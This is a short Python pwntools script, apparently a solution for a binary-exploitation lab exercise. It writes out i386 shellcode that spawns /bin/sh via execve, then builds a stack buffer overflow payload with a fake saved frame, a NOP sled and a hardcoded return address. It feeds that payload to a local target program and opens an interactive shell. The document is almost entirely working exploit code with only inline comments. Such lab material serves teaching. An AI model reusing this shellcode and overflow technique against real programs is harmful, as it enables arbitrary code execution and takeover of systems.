#!/usr/bin/env python3

from pwn import *

context.update(arch='i386', os='linux')

shellcode = '''
    /* execve(path='/bin///sh', argv=['sh'], envp=0) */
    /* push '/bin///sh\x00' */
    push 0x68
    push 0x732f2f2f
    push 0x6e69622f
    mov ebx, esp
    /* push argument array ['sh\x00'] */
    /* push 'sh\x00\x00' */
    push 0x1010101
    xor dword ptr [esp], 0x1016972
    xor ecx, ecx
    push ecx /* null terminate */
    push 4
    pop ecx
    add ecx, esp
    push ecx /* 'sh\x00' */
    mov ecx, esp
    xor edx, edx
    /* call execve() */
    push 0x4b /* 0xb */
    pop eax
    xor eax, 0x40
    int 0x80
'''
bufstart = 0xffffdcec
payload = p32(0xffffffff)# start fake stack (fake EBX value)
payload += p32(0xeeeeeeee)# fake ESI
payload += p32(bufstart+0x500)# fake EBP
payload += p32(bufstart+0x10)# pointer to inside nopsled
payload += b'\x90'*32 # nopsled
payload += asm(shellcode)
payload += b'\x90'*(264-len(payload))
payload += p32(bufstart+0x8) # ebp value. then, esp will be moved here, and ebp will be popped off. esp will then point to 0xffffdce4, which will contain the 2nd value. when ret is executed, we will redirect there. 
print(f"[*] Payload (execve /bin/sh): ")
print(payload)

import os 
env = dict(os.environ)
env = {}
#p = process(['/home/lab03/jmp-to-stack/target', payload], env=env)
#gdb.attach(p, gdbscript='init-pwndbg')
p = process(['/home/lab03/unusual-main/target'], env=env)
p.sendline(payload)
p.interactive()
